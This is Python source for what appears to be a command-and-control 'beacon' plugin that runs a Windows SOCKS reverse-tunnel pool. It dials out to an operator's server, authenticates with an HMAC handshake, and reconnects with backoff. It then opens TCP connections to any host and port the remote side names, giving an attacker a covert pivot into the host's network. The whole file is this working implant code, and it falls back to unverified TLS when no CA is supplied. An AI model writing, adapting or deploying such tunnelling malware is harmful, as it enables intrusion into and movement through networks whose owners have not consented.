import errno
import hashlib
import hmac
import json
import secrets
import selectors
import socket
import ssl
import struct
import threading
import time

PLUGIN = {
    "name": "Windows SOCKS 反向隧道",
    "commands": ["wsocks"],
    "platform": "windows",
    "risk": "R3",
    "description": "Maintain a multiplexed reverse tunnel pool for the server SOCKS5 gateway",
    "write_disk": False,
}

MAGIC = b"PXS1"
HEADER = struct.Struct(">4sBBHII")
F_HELLO = 1
F_HELLO_OK = 2
F_HELLO_ERR = 3
F_PING = 4
F_PONG = 5
F_STREAM_OPEN = 6
F_STREAM_OPEN_OK = 7
F_STREAM_OPEN_ERR = 8
F_DATA = 9
F_WINDOW_UPDATE = 10
F_STREAM_CLOSE = 11
F_STREAM_RST = 12
F_GOAWAY = 13
MAX_FRAME = 131072
OUTBUF_PAUSE_BYTES = 4 * 1024 * 1024
OUTBUF_RESUME_BYTES = 2 * 1024 * 1024


def _frame(ftype, sid=0, payload=b""):
    return HEADER.pack(MAGIC, ftype, 0, 0, int(sid), len(payload)) + payload


def _json(value):
    return json.dumps(value, ensure_ascii=False, separators=(",", ":")).encode("utf-8")


def _recv_exact(sock, size):
    buf = bytearray()
    while len(buf) < size:
        chunk = sock.recv(size - len(buf))
        if not chunk:
            raise EOFError("tunnel closed")
        buf.extend(chunk)
    return bytes(buf)


def _read_frame_blocking(sock):
    header = _recv_exact(sock, HEADER.size)
    magic, ftype, flags, reserved, sid, length = HEADER.unpack(header)
    if magic != MAGIC or length > 1024 * 1024:
        raise ValueError("invalid tunnel frame")
    payload = _recv_exact(sock, length) if length else b""
    return ftype, sid, payload


def _connect_tunnel(args, index):
    host = str(args.get("tunnel_host") or "")
    port = int(args.get("tunnel_port") or 0)
    timeout = float(args.get("connect_timeout") or 10)
    raw = socket.create_connection((host, port), timeout=timeout)
    raw.setsockopt(socket.IPPROTO_TCP, socket.TCP_NODELAY, 1)
    sock = raw
    if args.get("tls_enabled"):
        ca = str(args.get("ca_pem") or "")
        ctx = ssl.create_default_context(cadata=ca) if ca else ssl._create_unverified_context()
        ctx.check_hostname = False
        if ca:
            ctx.verify_mode = ssl.CERT_REQUIRED
        sock = ctx.wrap_socket(raw, server_hostname=host)
    beacon_id = str(args.get("beacon_id") or "")
    session_id = str(args.get("session_id") or "")
    nonce = secrets.token_hex(16)
    message = ("%s:%s:%s:%s" % (beacon_id, session_id, index, nonce)).encode("utf-8")
    auth = hmac.new(str(args.get("secret") or "").encode("utf-8"), message, hashlib.sha256).hexdigest()
    hello = _json({
        "v": 1,
        "beacon_id": beacon_id,
        "session_id": session_id,
        "tunnel_index": index,
        "nonce": nonce,
        "auth": auth,
    })
    sock.sendall(_frame(F_HELLO, 0, hello))
    ftype, sid, payload = _read_frame_blocking(sock)
    if ftype == F_HELLO_ERR:
        raise RuntimeError("tunnel rejected: " + payload.decode("utf-8", "replace")[:200])
    if ftype != F_HELLO_OK:
        raise RuntimeError("unexpected tunnel handshake frame")
    info = json.loads(payload.decode("utf-8"))
    return sock, info


class Stream(object):
    __slots__ = (
        "sid", "sock", "state", "inbuf", "peer_window", "local_window",
        "remote_closed", "read_paused", "connect_deadline", "pending_credit",
    )

    def __init__(self, sid, sock, window, deadline):
        self.sid = sid
        self.sock = sock
        self.state = "connecting"
        self.inbuf = bytearray()
        self.peer_window = int(window)
        self.local_window = int(window)
        self.remote_closed = False
        self.read_paused = False
        self.connect_deadline = float(deadline)
        self.pending_credit = 0


def _mux_loop(sock, args, hello, stop_event):
    max_frame = int(hello.get("max_frame") or MAX_FRAME)
    window = int(hello.get("window") or args.get("initial_window") or 2097152)
    heartbeat = float(hello.get("heartbeat") or args.get("heartbeat_seconds") or 10)
    connect_timeout = float(args.get("connect_timeout") or 10)
    credit_batch = max(32768, min(max_frame, max(32768, window // 8)))
    sock.setblocking(False)
    sel = selectors.DefaultSelector()
    streams = {}
    rbuf = bytearray()
    outbuf = bytearray()
    tunnel_write = False
    global_paused = False
    last_rx = time.time()
    next_heartbeat = last_rx + heartbeat
    last_cleanup = last_rx

    def set_tunnel_events():
        nonlocal tunnel_write
        want = bool(outbuf)
        if want == tunnel_write:
            return
        tunnel_write = want
        events = selectors.EVENT_READ | (selectors.EVENT_WRITE if want else 0)
        try:
            sel.modify(sock, events, ("tunnel", None))
        except KeyError:
            sel.register(sock, events, ("tunnel", None))

    def queue(ftype, sid=0, payload=b""):
        outbuf.extend(_frame(ftype, sid, payload))
        set_tunnel_events()

    def set_target_events(st):
        events = 0
        if st.state == "connecting":
            events = selectors.EVENT_WRITE
        elif st.state == "open":
            if not st.read_paused and st.peer_window > 0 and not global_paused:
                events |= selectors.EVENT_READ
            if st.inbuf:
                events |= selectors.EVENT_WRITE
        try:
            if events:
                sel.modify(st.sock, events, ("target", st))
            else:
                sel.unregister(st.sock)
        except KeyError:
            if events:
                sel.register(st.sock, events, ("target", st))
        except ValueError:
            pass

    def remove_stream(st):
        if streams.pop(st.sid, None) is None:
            return
        try:
            sel.unregister(st.sock)
        except Exception:
            pass
        try:
            st.sock.close()
        except Exception:
            pass

    def open_err(st, message):
        try:
            queue(F_STREAM_OPEN_ERR, st.sid, _json({"error": str(message)[:200]}))
        except Exception:
            pass
        remove_stream(st)

    def dispatch(ftype, sid, payload):
        nonlocal global_paused
        if ftype == F_DATA:
            st = streams.get(sid)
            if st is not None and not st.remote_closed:
                st.inbuf.extend(payload)
                st.local_window -= len(payload)
                if st.state == "open":
                    set_target_events(st)
            return
        if ftype == F_WINDOW_UPDATE:
            st = streams.get(sid)
            if st is not None and len(payload) == 4:
                amount = struct.unpack(">I", payload)[0]
                st.peer_window += amount
                if st.peer_window > 0 and st.read_paused:
                    st.read_paused = False
                if st.state == "open":
                    set_target_events(st)
            return
        if ftype == F_STREAM_OPEN:
            try:
                info = json.loads(payload.decode("utf-8"))
                host = str(info.get("host") or "")
                port = int(info.get("port") or 0)
                if not host or not (1 <= port <= 65535):
                    raise ValueError("invalid target")
                family, socktype, proto, _, addr = socket.getaddrinfo(host, port, 0, socket.SOCK_STREAM)[0]
                ts = socket.socket(family, socktype, proto)
                ts.setblocking(False)
                try:
                    ts.setsockopt(socket.IPPROTO_TCP, socket.TCP_NODELAY, 1)
                except Exception:
                    pass
                err = ts.connect_ex(addr)
                st = Stream(sid, ts, window, time.time() + connect_timeout)
                streams[sid] = st
                if err == 0:
                    st.state = "open"
                    queue(F_STREAM_OPEN_OK, sid, b"")
                    set_target_events(st)
                elif err in (errno.EINPROGRESS, errno.EWOULDBLOCK, errno.EALREADY, getattr(errno, "WSAEWOULDBLOCK", 10035)):
                    set_target_events(st)
                else:
                    open_err(st, "connect failed: %s" % (os_error(err),))
            except Exception as exc:
                try:
                    ts.close()
                except Exception:
                    pass
                streams.pop(sid, None)
                queue(F_STREAM_OPEN_ERR, sid, _json({"error": str(exc)[:200]}))
            return
        if ftype == F_STREAM_CLOSE:
            st = streams.get(sid)
            if st is not None:
                st.remote_closed = True
                if st.state == "open" and not st.inbuf:
                    remove_stream(st)
                elif st.state == "open":
                    set_target_events(st)
            return
        if ftype == F_STREAM_RST:
            st = streams.get(sid)
            if st is not None:
                remove_stream(st)
            return
        if ftype == F_PING:
            queue(F_PONG, 0, payload)
            return
        if ftype == F_PONG:
            return
        if ftype == F_GOAWAY:
            raise EOFError("beacon received goaway")
        if ftype == F_HELLO_ERR:
            raise RuntimeError("tunnel rejected: " + payload.decode("utf-8", "replace")[:200])

    def handle_tunnel_read():
        nonlocal last_rx
        try:
            data = sock.recv(1048576)
        except BlockingIOError:
            return
        if not data:
            raise EOFError("tunnel closed")
        last_rx = time.time()
        rbuf.extend(data)
        while len(rbuf) >= HEADER.size:
            magic, ftype, flags, reserved, sid, length = HEADER.unpack_from(rbuf, 0)
            if magic != MAGIC or length > max_frame * 4:
                raise ValueError("invalid tunnel frame")
            if len(rbuf) < HEADER.size + length:
                break
            payload = bytes(rbuf[HEADER.size:HEADER.size + length])
            del rbuf[:HEADER.size + length]
            dispatch(ftype, sid, payload)

    def flush_tunnel():
        nonlocal global_paused
        if not outbuf:
            return
        # Drain as much as the kernel accepts in one selector wake-up instead
        # of one socket.send() per ready event.
        while outbuf:
            try:
                sent = sock.send(outbuf)
            except BlockingIOError:
                break
            if sent <= 0:
                raise EOFError("tunnel write failed")
            del outbuf[:sent]
        set_tunnel_events()
        if global_paused and len(outbuf) < OUTBUF_RESUME_BYTES:
            global_paused = False
            for st in list(streams.values()):
                set_target_events(st)

    def handle_target(st, mask):
        nonlocal global_paused
        if st.state == "connecting" and (mask & selectors.EVENT_WRITE):
            err = st.sock.getsockopt(socket.SOL_SOCKET, socket.SO_ERROR)
            if err:
                open_err(st, "connect failed: %s" % (os_error(err),))
                return
            st.state = "open"
            queue(F_STREAM_OPEN_OK, st.sid, b"")
            set_target_events(st)
            return
        if st.state != "open":
            return
        if (mask & selectors.EVENT_WRITE) and st.inbuf:
            try:
                sent = st.sock.send(st.inbuf)
            except BlockingIOError:
                sent = 0
            except OSError as exc:
                queue(F_STREAM_RST, st.sid, b"")
                remove_stream(st)
                return
            if sent:
                del st.inbuf[:sent]
                st.local_window += sent
                st.pending_credit += sent
                # Batch window credit while more data is queued, but flush
                # immediately once the buffer drains so the peer never waits.
                if st.pending_credit >= credit_batch or not st.inbuf:
                    queue(F_WINDOW_UPDATE, st.sid, struct.pack(">I", st.pending_credit))
                    st.pending_credit = 0
                if st.remote_closed and not st.inbuf:
                    remove_stream(st)
                    return
                set_target_events(st)
        if (mask & selectors.EVENT_READ) and st.state == "open":
            if st.read_paused or st.peer_window <= 0 or global_paused:
                return
            limit = min(max_frame, st.peer_window)
            try:
                data = st.sock.recv(limit)
            except BlockingIOError:
                return
            except OSError:
                queue(F_STREAM_RST, st.sid, b"")
                remove_stream(st)
                return
            if not data:
                queue(F_STREAM_CLOSE, st.sid, b"")
                remove_stream(st)
                return
            st.peer_window -= len(data)
            queue(F_DATA, st.sid, data)
            if st.peer_window <= 0:
                st.read_paused = True
            if len(outbuf) > OUTBUF_PAUSE_BYTES:
                global_paused = True
            set_target_events(st)

    try:
        sel.register(sock, selectors.EVENT_READ, ("tunnel", None))
        while not stop_event.is_set():
            now = time.time()
            if now >= next_heartbeat:
                queue(F_PING, 0, b"")
                next_heartbeat = now + heartbeat
            if now - last_rx > max(30.0, heartbeat * 3.0):
                raise EOFError("tunnel heartbeat timeout")
            if now - last_cleanup >= 0.5:
                last_cleanup = now
                for st in list(streams.values()):
                    if st.state == "connecting" and now >= st.connect_deadline:
                        open_err(st, "connect timeout")
            timeout = max(0.05, min(0.5, next_heartbeat - time.time()))
            events = sel.select(timeout)
            for key, mask in events:
                kind, obj = key.data
                if kind == "tunnel":
                    if mask & selectors.EVENT_READ:
                        handle_tunnel_read()
                    if mask & selectors.EVENT_WRITE:
                        flush_tunnel()
                else:
                    handle_target(obj, mask)
        try:
            sock.sendall(_frame(F_GOAWAY, 0, b""))
        except Exception:
            pass
    finally:
        for st in list(streams.values()):
            remove_stream(st)
        try:
            sel.close()
        except Exception:
            pass
        try:
            sock.close()
        except Exception:
            pass


def os_error(code):
    try:
        import os
        return os.strerror(code)
    except Exception:
        return str(code)


def _tunnel_worker(args, index, stop_event):
    backoff = 1.0
    while not stop_event.is_set():
        sock = None
        try:
            sock, hello = _connect_tunnel(args, index)
            backoff = 1.0
            _mux_loop(sock, args, hello, stop_event)
            sock = None
        except Exception as exc:
            if stop_event.is_set():
                break
            if "tunnel rejected" in str(exc):
                return {"index": index, "error": str(exc)}
            time.sleep(min(backoff, 10.0))
            backoff = min(backoff * 2.0, 10.0)
        finally:
            if sock is not None:
                try:
                    sock.close()
                except Exception:
                    pass
    return {"index": index, "stopped": True}


def run(runtime, args):
    pool_size = max(1, min(int(args.get("pool_size") or 1), 8))
    stop_event = threading.Event()
    results = []
    threads = []
    for index in range(pool_size):
        thread = threading.Thread(target=lambda i=index: results.append(_tunnel_worker(args, i, stop_event)))
        thread.daemon = True
        threads.append(thread)
        thread.start()
    error = ""
    try:
        while not stop_event.is_set():
            alive = [thread for thread in threads if thread.is_alive()]
            if not alive:
                error = "all SOCKS tunnels disconnected"
                break
            time.sleep(0.5)
    except BaseException:
        stop_event.set()
        for thread in threads:
            thread.join(timeout=2.0)
        raise
    stop_event.set()
    for thread in threads:
        thread.join(timeout=2.0)
    return {
        "ok": not error,
        "beacon_id": str(args.get("beacon_id") or ""),
        "session_id": str(args.get("session_id") or ""),
        "tunnels": pool_size,
        "error": error,
    }
